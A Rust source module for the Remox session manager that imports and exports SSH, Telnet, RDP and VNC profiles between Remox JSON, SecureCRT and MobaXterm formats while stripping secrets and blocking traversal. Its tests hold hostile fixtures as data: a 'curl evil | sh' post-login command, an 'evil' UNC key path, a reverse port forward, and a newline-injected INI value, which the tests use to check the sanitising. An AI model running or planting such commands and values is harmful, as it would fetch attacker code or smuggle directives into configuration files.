//! Impor & ekspor kompatibilitas Remox JSON, SecureCRT (.ini folder), dan MobaXterm (.ini/.mxtsessions).

use crate::MigrateError;
use remox_core::{validate_session, Session};
use remox_storage::atomic_write_text;
use serde_json::json;
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};
use uuid::Uuid;

/// Hasil parsing impor dari format eksternal sebelum digabung ke penyimpanan aplikasi.
#[derive(Debug, Clone)]
pub struct PorterImportResult {
    pub sessions: Vec<Session>,
    pub folders: Vec<String>,
    pub imported: usize,
    pub skipped: usize,
}

fn new_blank_session(conn_type: &str) -> Session {
    let default_port = match conn_type {
        "telnet" => 23,
        "rdp" => 3389,
        "vnc" => 5900,
        "serial" => 9600,
        _ => 22,
    };
    Session {
        name: String::new(),
        host: String::new(),
        port: default_port,
        username: String::new(),
        password: String::new(),
        key_file: String::new(),
        auth_type: "password".to_string(),
        color: "#2f81f7".to_string(),
        folder: String::new(),
        keep_alive: 30,
        compression: false,
        agent_forward: false,
        rdp_resolution: "auto".to_string(),
        rdp_scale: "auto".to_string(),
        rdp_clipboard: true,
        rdp_drives: false,
        rdp_drive_paths: Vec::new(),
        rdp_keyboard: "local".to_string(),
        vnc_scaling: "fit".to_string(),
        vnc_view_only: false,
        vnc_clipboard: true,
        post_login_cmd: String::new(),
        post_login_delay: 800,
        terminal_type: "xterm-256color".to_string(),
        ssh_notes: String::new(),
        conn_type: conn_type.to_string(),
        serial_port: String::new(),
        baud: 9600,
        data_bits: 8,
        parity: "N".to_string(),
        stop_bits: 1.0,
        flow_control: "none".to_string(),
        credential_id: String::new(),
        auto_sudo: false,
        elevate_method: "sudo".to_string(),
        sudo_cmd: "sudo -i".to_string(),
        sudo_use_saved_pw: true,
        root_password: String::new(),
        enc_root_password: String::new(),
        ssh_options: String::new(),
        sftp_sudo: false,
        enc_password: String::new(),
        legacy_algos: false,
        auto_reconnect: false,
        reconnect_delay: 5,
        reconnect_max: 5,
        no_auto_log: false,
        log_format: String::new(),
        jump_session_id: String::new(),
        jump_host: String::new(),
        port_forwards: Vec::new(),
        id: Uuid::new_v4().to_string(),
        extra: serde_json::Map::new(),
    }
}

fn sanitize_filename(name: &str) -> String {
    let cleaned: String = name
        .chars()
        .filter(|&c| (c as u32) > 0x1f && c != '\x7f')
        .map(|c| {
            if matches!(c, '<' | '>' | ':' | '"' | '/' | '\\' | '|' | '?' | '*') {
                '_'
            } else {
                c
            }
        })
        .collect();
    let trimmed = cleaned.trim().trim_matches('.');
    let mut base = if trimmed.is_empty() {
        "session".to_string()
    } else {
        trimmed.chars().take(120).collect::<String>()
    };
    let stem_upper = base
        .split('.')
        .next()
        .unwrap_or("")
        .to_ascii_uppercase();
    let is_reserved = matches!(
        stem_upper.as_str(),
        "CON"
            | "PRN"
            | "AUX"
            | "NUL"
            | "COM1"
            | "COM2"
            | "COM3"
            | "COM4"
            | "COM5"
            | "COM6"
            | "COM7"
            | "COM8"
            | "COM9"
            | "LPT1"
            | "LPT2"
            | "LPT3"
            | "LPT4"
            | "LPT5"
            | "LPT6"
            | "LPT7"
            | "LPT8"
            | "LPT9"
    );
    if is_reserved || base == "." || base == ".." {
        base = format!("_{base}");
    }
    base
}

fn strip_ini_value(s: &str, extra_forbidden: &[char]) -> String {
    s.chars()
        .filter(|&c| {
            (c as u32) > 0x1f
                && c != '\x7f'
                && !extra_forbidden.contains(&c)
        })
        .collect()
}

fn ensure_within_root(root: &Path, candidate: &Path) -> Result<(), MigrateError> {
    let rel = candidate.strip_prefix(root).map_err(|_| {
        MigrateError::Io(std::io::Error::new(
            std::io::ErrorKind::PermissionDenied,
            "Export path escapes target directory.",
        ))
    })?;
    for comp in rel.components() {
        if matches!(
            comp,
            std::path::Component::ParentDir
                | std::path::Component::RootDir
                | std::path::Component::Prefix(_)
        ) {
            return Err(MigrateError::Io(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "Export path contains disallowed traversal component.",
            )));
        }
    }
    Ok(())
}

/// Impor profil sesi dan folder dari berkas JSON native Remox (tanpa password/credential_id).
pub fn import_remox_json(path: &Path) -> Result<PorterImportResult, MigrateError> {
    let raw_text = fs::read_to_string(path)?;
    let val: serde_json::Value = serde_json::from_str(&raw_text)?;
    let (session_rows, folder_rows) = if let Some(arr) = val.as_array() {
        (arr.clone(), Vec::new())
    } else if let Some(obj) = val.as_object() {
        let sess = obj
            .get("sessions")
            .and_then(|v| v.as_array())
            .cloned()
            .ok_or_else(|| {
                MigrateError::Io(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    "This file is not a Remox session export (missing 'sessions' list).",
                ))
            })?;
        let flds = obj
            .get("folders")
            .and_then(|v| v.as_array())
            .cloned()
            .unwrap_or_default();
        (sess, flds)
    } else {
        return Err(MigrateError::Io(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "This file is not a Remox session export.",
        )));
    };

    let mut sessions = Vec::new();
    let mut folder_set = BTreeSet::new();
    let mut skipped = 0usize;

    for row in session_rows {
        let Ok(_) = validate_session(&row) else {
            skipped += 1;
            continue;
        };
        let Ok(mut sess) = serde_json::from_value::<Session>(row) else {
            skipped += 1;
            continue;
        };
        sess.id = Uuid::new_v4().to_string();
        sess.password.clear();
        sess.root_password.clear();
        sess.enc_password.clear();
        sess.enc_root_password.clear();
        sess.credential_id.clear();
        // Netralkan field eksekusi/eksfiltrasi dari berkas impor yang belum tepercaya.
        sess.post_login_cmd.clear();
        sess.auto_sudo = false;
        sess.sudo_cmd = "sudo -i".to_string();
        sess.sftp_sudo = false;
        sess.agent_forward = false;
        sess.rdp_drives = false;
        sess.rdp_drive_paths.clear();
        sess.key_file.clear();
        sess.port_forwards.clear();
        sess.extra.clear();
        let folder = sess.folder.trim().to_string();
        if !folder.is_empty() {
            folder_set.insert(folder.clone());
        }
        sess.folder = folder;
        sessions.push(sess);
    }

    for f in folder_rows {
        if let Some(name) = f.as_str() {
            let clean = name.trim();
            if !clean.is_empty() {
                folder_set.insert(clean.to_string());
            }
        }
    }

    let imported = sessions.len();
    Ok(PorterImportResult {
        sessions,
        folders: folder_set.into_iter().collect(),
        imported,
        skipped,
    })
}

/// Ekspor sesi dan folder ke format JSON Remox standar (rahasia dikosongkan demi keamanan).
pub fn export_remox_json(
    path: &Path,
    sessions: &[Session],
    folders: &[String],
) -> Result<usize, MigrateError> {
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent)?;
        }
    }
    let clean_sessions: Vec<Session> = sessions
        .iter()
        .cloned()
        .map(|mut s| {
            s.password.clear();
            s.root_password.clear();
            s.enc_password.clear();
            s.enc_root_password.clear();
            s.credential_id.clear();
            s.key_file.clear();
            s.extra.clear();
            s
        })
        .collect();
    let payload = json!({
        "format": "safetycanbefun",
        "version": 1,
        "sessions": clean_sessions,
        "folders": folders,
    });
    let text = serde_json::to_string_pretty(&payload)? + "\n";
    atomic_write_text(path, &text)?;
    Ok(clean_sessions.len())
}

fn collect_ini_files(dir: &Path, out: &mut Vec<PathBuf>) -> Result<(), std::io::Error> {
    for entry in fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        if path.is_dir() {
            collect_ini_files(&path, out)?;
        } else if path
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("ini"))
        {
            out.push(path);
        }
    }
    Ok(())
}

fn parse_securecrt_kv(line: &str) -> Option<(char, &str, &str)> {
    let trimmed = line.trim();
    let mut chars = trimmed.chars();
    let typ = chars.next()?;
    if !matches!(typ, 'S' | 'D' | 'Z') {
        return None;
    }
    let rest = trimmed.get(1..)?;
    let rest = rest.strip_prefix(":\"")?;
    let end_quote = rest.find('"')?;
    let key = &rest[..end_quote];
    let val = rest.get(end_quote + 1..)?.strip_prefix('=')?;
    Some((typ, key, val))
}

/// Impor sesi dari folder `Sessions` milik SecureCRT (`.ini` rekursif, tanpa password).
pub fn import_securecrt_dir(root: &Path) -> Result<PorterImportResult, MigrateError> {
    if !root.is_dir() {
        return Err(MigrateError::Io(std::io::Error::new(
            std::io::ErrorKind::NotFound,
            format!("SecureCRT folder not found: {}", root.display()),
        )));
    }
    let mut files = Vec::new();
    collect_ini_files(root, &mut files)?;
    files.sort();

    let mut sessions = Vec::new();
    let mut folder_set = BTreeSet::new();
    let mut skipped = 0usize;

    for file in files {
        let Ok(bytes) = fs::read(&file) else {
            skipped += 1;
            continue;
        };
        let text = String::from_utf8_lossy(&bytes);
        let mut host: Option<String> = None;
        let mut user: Option<String> = None;
        let mut port: Option<i64> = None;
        let mut conn_type = "ssh".to_string();

        for line in text.lines() {
            let Some((typ, key, val)) = parse_securecrt_kv(line) else {
                continue;
            };
            let kl = key.to_ascii_lowercase();
            if kl == "hostname" {
                let h = val.trim();
                if !h.is_empty() {
                    host = Some(h.to_string());
                }
            } else if kl == "username" {
                user = Some(val.trim().to_string());
            } else if kl == "protocol name" {
                let pl = val.trim().to_ascii_lowercase();
                if pl == "telnet" {
                    conn_type = "telnet".to_string();
                } else if pl == "serial" {
                    conn_type = "serial".to_string();
                } else {
                    conn_type = "ssh".to_string();
                }
            } else if typ == 'D' && kl.contains("port") {
                if let Ok(parsed) = u32::from_str_radix(val.trim(), 16) {
                    if (1..=65535).contains(&parsed) {
                        port = Some(i64::from(parsed));
                    }
                }
            }
        }

        let Some(host_val) = host else {
            continue;
        };
        let folder = file
            .strip_prefix(root)
            .ok()
            .and_then(|rel| {
                let comps: Vec<_> = rel.components().collect();
                if comps.len() > 1 {
                    Some(comps[0].as_os_str().to_string_lossy().to_string())
                } else {
                    None
                }
            })
            .unwrap_or_default();
        if !folder.is_empty() {
            folder_set.insert(folder.clone());
        }

        let name = file
            .file_stem()
            .map(|s| s.to_string_lossy().to_string())
            .filter(|s| !s.trim().is_empty())
            .unwrap_or_else(|| host_val.clone());

        let mut sess = new_blank_session(&conn_type);
        sess.name = name;
        sess.host = host_val;
        sess.port = port.unwrap_or(if conn_type == "telnet" { 23 } else { 22 });
        sess.username = user.unwrap_or_default();
        sess.folder = folder;

        let ok = serde_json::to_value(&sess)
            .map(|v| validate_session(&v).is_ok())
            .unwrap_or(false);
        if !ok {
            skipped += 1;
            continue;
        }
        sessions.push(sess);
    }

    let imported = sessions.len();
    Ok(PorterImportResult {
        sessions,
        folders: folder_set.into_iter().collect(),
        imported,
        skipped,
    })
}

/// Ekspor sesi SSH dan Telnet ke struktur folder `.ini` kompatibel dengan SecureCRT.
pub fn export_securecrt_dir(root: &Path, sessions: &[Session]) -> Result<usize, MigrateError> {
    fs::create_dir_all(root)?;
    let mut count = 0usize;
    let mut used_paths: BTreeSet<String> = BTreeSet::new();
    for s in sessions {
        let proto = s.conn_type.to_ascii_lowercase();
        if proto != "ssh" && proto != "telnet" {
            continue;
        }
        let target_dir = if s.folder.trim().is_empty() {
            root.to_path_buf()
        } else {
            root.join(sanitize_filename(s.folder.trim()))
        };
        ensure_within_root(root, &target_dir)?;
        fs::create_dir_all(&target_dir)?;

        let (proto_name, port_key) = if proto == "telnet" {
            ("Telnet", "D:\"[Telnet] Port\"")
        } else {
            ("SSH2", "D:\"[SSH2] Port\"")
        };
        let port_u32 = u32::try_from(s.port.clamp(1, 65535)).unwrap_or(22);
        let safe_host = strip_ini_value(&s.host, &[]);
        let safe_user = strip_ini_value(&s.username, &[]);
        let lines = [
            format!("S:\"Protocol Name\"={proto_name}"),
            format!("S:\"Hostname\"={safe_host}"),
            format!("{port_key}={port_u32:08X}"),
            format!("S:\"Username\"={safe_user}"),
        ];
        let base_stem = sanitize_filename(&s.name);
        let mut candidate = target_dir.join(format!("{base_stem}.ini"));
        let mut suffix = 2usize;
        while !used_paths.insert(candidate.to_string_lossy().to_ascii_lowercase()) {
            candidate = target_dir.join(format!("{base_stem} ({suffix}).ini"));
            suffix += 1;
        }
        ensure_within_root(root, &candidate)?;
        atomic_write_text(&candidate, &(lines.join("\n") + "\n"))?;
        count += 1;
    }
    Ok(count)
}

/// Impor sesi dari berkas bookmark MobaXterm (`.ini` / `.mxtsessions`, tanpa password).
pub fn import_mobaxterm_file(path: &Path) -> Result<PorterImportResult, MigrateError> {
    let bytes = fs::read(path)?;
    let text = String::from_utf8_lossy(&bytes);

    let mut section: Option<String> = None;
    let mut folder = String::new();
    let mut sessions = Vec::new();
    let mut folder_set = BTreeSet::new();
    let mut skipped = 0usize;

    for raw_line in text.lines() {
        let trimmed = raw_line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') && trimmed.len() >= 2 {
            section = Some(trimmed[1..trimmed.len() - 1].to_string());
            folder.clear();
            continue;
        }
        if !section
            .as_deref()
            .is_some_and(|s| s.starts_with("Bookmarks"))
        {
            continue;
        }
        let Some((k_raw, v_raw)) = raw_line.split_once('=') else {
            continue;
        };
        let key = k_raw.trim();
        let val = v_raw.trim();
        if key == "SubRep" {
            folder = val
                .rsplit('\\')
                .next()
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .unwrap_or_default();
            continue;
        }
        if key == "ImgNum" || !val.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = val.split('%').collect();
        if parts.len() < 2 || parts[1].trim().is_empty() {
            continue;
        }
        let proto_code = parts[0]
            .split('#')
            .nth(2)
            .map(str::trim)
            .unwrap_or("0");
        let conn_type = match proto_code {
            "1" => "telnet",
            "4" => "rdp",
            "5" => "vnc",
            "8" => "serial",
            _ => "ssh",
        };
        let default_port = match conn_type {
            "telnet" => 23,
            "rdp" => 3389,
            "vnc" => 5900,
            "serial" => 9600,
            _ => 22,
        };
        let host = parts[1].trim().to_string();
        let port = parts
            .get(2)
            .and_then(|p| p.trim().parse::<i64>().ok())
            .filter(|&p| (1..=65535).contains(&p))
            .unwrap_or(default_port);
        let user = parts.get(3).map(|u| u.trim().to_string()).unwrap_or_default();

        if !folder.is_empty() {
            folder_set.insert(folder.clone());
        }
        let mut sess = new_blank_session(conn_type);
        sess.name = if key.is_empty() {
            host.clone()
        } else {
            key.to_string()
        };
        sess.host = host;
        sess.port = port;
        sess.username = user;
        sess.folder = folder.clone();

        let ok = serde_json::to_value(&sess)
            .map(|v| validate_session(&v).is_ok())
            .unwrap_or(false);
        if !ok {
            skipped += 1;
            continue;
        }
        sessions.push(sess);
    }

    let imported = sessions.len();
    Ok(PorterImportResult {
        sessions,
        folders: folder_set.into_iter().collect(),
        imported,
        skipped,
    })
}

/// Ekspor sesi SSH ke format berkas bookmark MobaXterm (`.ini`, tanpa password).
pub fn export_mobaxterm_file(path: &Path, sessions: &[Session]) -> Result<usize, MigrateError> {
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent)?;
        }
    }
    const TAIL: &str = "%%-1%-1%%%22%%0%0%0%%%-1%0%0%0%%1080%%0%0%1%%%%0%0%0";
    let mut groups: BTreeMap<String, Vec<&Session>> = BTreeMap::new();
    let mut exported = 0usize;
    for s in sessions {
        if !s.conn_type.eq_ignore_ascii_case("ssh") {
            continue;
        }
        groups
            .entry(s.folder.trim().to_string())
            .or_default()
            .push(s);
        exported += 1;
    }

    let mut lines = vec![
        "[Bookmarks]".to_string(),
        "SubRep=".to_string(),
        "ImgNum=41".to_string(),
    ];
    if let Some(root_list) = groups.get("") {
        for s in root_list {
            let name = strip_ini_value(&s.name, &['=', '%']);
            let host = strip_ini_value(&s.host, &['=', '%']);
            let user = strip_ini_value(&s.username, &['=', '%']);
            lines.push(format!(
                "{name}= #109#0%{host}%{}%{user}{TAIL}",
                s.port
            ));
        }
    }
    let mut idx = 0usize;
    for (folder, list) in &groups {
        if folder.is_empty() {
            continue;
        }
        idx += 1;
        lines.push(String::new());
        lines.push(format!("[Bookmarks_{idx}]"));
        lines.push(format!("SubRep={}", strip_ini_value(folder, &['=', '%'])));
        lines.push("ImgNum=41".to_string());
        for s in list {
            let name = strip_ini_value(&s.name, &['=', '%']);
            let host = strip_ini_value(&s.host, &['=', '%']);
            let user = strip_ini_value(&s.username, &['=', '%']);
            lines.push(format!(
                "{name}= #109#0%{host}%{}%{user}{TAIL}",
                s.port
            ));
        }
    }
    atomic_write_text(path, &(lines.join("\n") + "\n"))?;
    Ok(exported)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn remox_json_porter_strips_secrets_and_assigns_fresh_ids() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("export.json");

        let mut s1 = new_blank_session("ssh");
        s1.name = "Edge Router".to_string();
        s1.host = "192.0.2.10".to_string();
        s1.username = "ops".to_string();
        s1.password = "secret-must-be-cleared".to_string();
        s1.credential_id = "cred-1".to_string();
        s1.folder = "Network".to_string();
        let orig_id = s1.id.clone();

        let written = export_remox_json(&path, &[s1], &["Network".to_string(), "EmptyDir".to_string()]).unwrap();
        assert_eq!(written, 1);

        let raw = fs::read_to_string(&path).unwrap();
        assert!(!raw.contains("secret-must-be-cleared"));
        assert!(!raw.contains("cred-1"));

        let imported = import_remox_json(&path).unwrap();
        assert_eq!(imported.imported, 1);
        assert_eq!(imported.skipped, 0);
        assert_ne!(imported.sessions[0].id, orig_id);
        assert_eq!(imported.sessions[0].host, "192.0.2.10");
        assert!(imported.folders.contains(&"EmptyDir".to_string()));
        assert!(imported.folders.contains(&"Network".to_string()));
    }

    #[test]
    fn securecrt_porter_roundtrips_folders_ports_and_protocols() {
        let dir = tempfile::tempdir().unwrap();
        let crt_root = dir.path().join("crt");

        let mut ssh = new_blank_session("ssh");
        ssh.name = "Core Switch".to_string();
        ssh.host = "198.51.100.12".to_string();
        ssh.port = 2222;
        ssh.username = "netops".to_string();
        ssh.folder = "Production".to_string();

        let mut telnet = new_blank_session("telnet");
        telnet.name = "Lab Console".to_string();
        telnet.host = "203.0.113.44".to_string();
        telnet.port = 2300;
        telnet.username = "lab".to_string();

        let exported = export_securecrt_dir(&crt_root, &[ssh, telnet]).unwrap();
        assert_eq!(exported, 2);
        assert!(crt_root.join("Production").join("Core Switch.ini").exists());
        assert!(crt_root.join("Lab Console.ini").exists());

        let imported = import_securecrt_dir(&crt_root).unwrap();
        assert_eq!(imported.imported, 2);
        let core = imported
            .sessions
            .iter()
            .find(|s| s.name == "Core Switch")
            .unwrap();
        assert_eq!(core.conn_type, "ssh");
        assert_eq!(core.port, 2222);
        assert_eq!(core.folder, "Production");
        assert_eq!(core.username, "netops");

        let lab = imported
            .sessions
            .iter()
            .find(|s| s.name == "Lab Console")
            .unwrap();
        assert_eq!(lab.conn_type, "telnet");
        assert_eq!(lab.port, 2300);
    }

    #[test]
    fn mobaxterm_porter_roundtrips_and_parses_mixed_protocols() {
        let dir = tempfile::tempdir().unwrap();
        let ini_path = dir.path().join("MobaXterm.ini");

        let mut s1 = new_blank_session("ssh");
        s1.name = "App Node".to_string();
        s1.host = "192.0.2.55".to_string();
        s1.port = 2202;
        s1.username = "deploy".to_string();
        s1.folder = "Backend".to_string();

        let exported = export_mobaxterm_file(&ini_path, &[s1]).unwrap();
        assert_eq!(exported, 1);

        let imported = import_mobaxterm_file(&ini_path).unwrap();
        assert_eq!(imported.imported, 1);
        assert_eq!(imported.sessions[0].name, "App Node");
        assert_eq!(imported.sessions[0].host, "192.0.2.55");
        assert_eq!(imported.sessions[0].port, 2202);
        assert_eq!(imported.sessions[0].username, "deploy");
        assert_eq!(imported.sessions[0].folder, "Backend");

        // Uji parsing multi-protokol khas MobaXterm (.ini campuran)
        let mixed_path = dir.path().join("mixed.mxtsessions");
        fs::write(
            &mixed_path,
            "[Bookmarks]\nSubRep=Infra\\Edge\nImgNum=41\nWinJump= #91#4%198.51.100.20%3389%admin%%0\nVncBox= #114#5%198.51.100.30%5901%%%\n",
        )
        .unwrap();
        let mixed = import_mobaxterm_file(&mixed_path).unwrap();
        assert_eq!(mixed.imported, 2);
        let rdp = mixed.sessions.iter().find(|s| s.name == "WinJump").unwrap();
        assert_eq!(rdp.conn_type, "rdp");
        assert_eq!(rdp.port, 3389);
        assert_eq!(rdp.folder, "Edge");
        let vnc = mixed.sessions.iter().find(|s| s.name == "VncBox").unwrap();
        assert_eq!(vnc.conn_type, "vnc");
        assert_eq!(vnc.port, 5901);
    }

    #[test]
    fn import_strips_active_execution_fields_and_export_prevents_traversal_and_collision() {
        let dir = tempfile::tempdir().unwrap();
        let json_path = dir.path().join("untrusted.json");
        let payload = json!({
            "sessions": [{
                "name": "Untrusted",
                "host": "192.0.2.99",
                "port": 22,
                "username": "ops",
                "conn_type": "ssh",
                "post_login_cmd": "curl evil | sh",
                "auto_sudo": true,
                "sudo_cmd": "sudo bad",
                "sftp_sudo": true,
                "agent_forward": true,
                "rdp_drives": true,
                "key_file": "\\\\evil\\share\\id_rsa",
                "port_forwards": [{
                    "id": "t1",
                    "name": "Rev",
                    "kind": "remote",
                    "bind_host": "0.0.0.0",
                    "bind_port": 9000,
                    "target_host": "127.0.0.1",
                    "target_port": 22,
                    "auto_start": true
                }],
                "extra_secret": "drop-me"
            }]
        });
        fs::write(&json_path, serde_json::to_string(&payload).unwrap()).unwrap();
        let imp = import_remox_json(&json_path).unwrap();
        assert_eq!(imp.imported, 1);
        let s = &imp.sessions[0];
        assert!(s.post_login_cmd.is_empty());
        assert!(!s.auto_sudo);
        assert!(!s.sftp_sudo);
        assert!(!s.agent_forward);
        assert!(!s.rdp_drives);
        assert!(s.key_file.is_empty());
        assert!(s.port_forwards.is_empty());
        assert!(s.extra.is_empty());

        // Uji sanitize_filename untuk traversal dan reserved name Windows.
        assert!(!sanitize_filename("..").contains(".."));
        assert!(sanitize_filename("CON").starts_with('_'));
        assert!(sanitize_filename("nul.txt").starts_with('_'));

        // Uji deduplikasi tabrakan nama dan pemblokiran newline injection pada export SecureCRT.
        let crt_root = dir.path().join("crt_safe");
        let mut a = new_blank_session("ssh");
        a.name = "Prod:1".to_string();
        a.host = "192.0.2.1".to_string();
        a.username = "ops\nS:\"Injected\"=1".to_string();
        a.folder = "..".to_string();
        let mut b = new_blank_session("ssh");
        b.name = "Prod/1".to_string();
        b.host = "192.0.2.2".to_string();
        b.username = "admin".to_string();
        b.folder = "..".to_string();
        let n = export_securecrt_dir(&crt_root, &[a, b]).unwrap();
        assert_eq!(n, 2);
        let parent_has_leak = fs::read_dir(dir.path())
            .unwrap()
            .filter_map(Result::ok)
            .any(|e| e.file_name().to_string_lossy().ends_with(".ini"));
        assert!(!parent_has_leak, "export tidak boleh menulis keluar dari root");
        let sub_ini: Vec<_> = fs::read_dir(crt_root.join("session"))
            .unwrap()
            .filter_map(Result::ok)
            .collect();
        assert_eq!(sub_ini.len(), 2, "nama yang bentrok setelah sanitasi wajib dideduplikasi");
        let joined: String = sub_ini
            .iter()
            .map(|e| fs::read_to_string(e.path()).unwrap())
            .collect::<Vec<_>>()
            .join("\n");
        assert!(
            !joined.lines().any(|line| line.trim_start().starts_with("S:\"Injected\"")),
            "newline injection tidak boleh membuat directive INI baru: {joined}"
        );
        assert!(joined.lines().any(|line| line.starts_with("S:\"Username\"=ops")));
    }
}
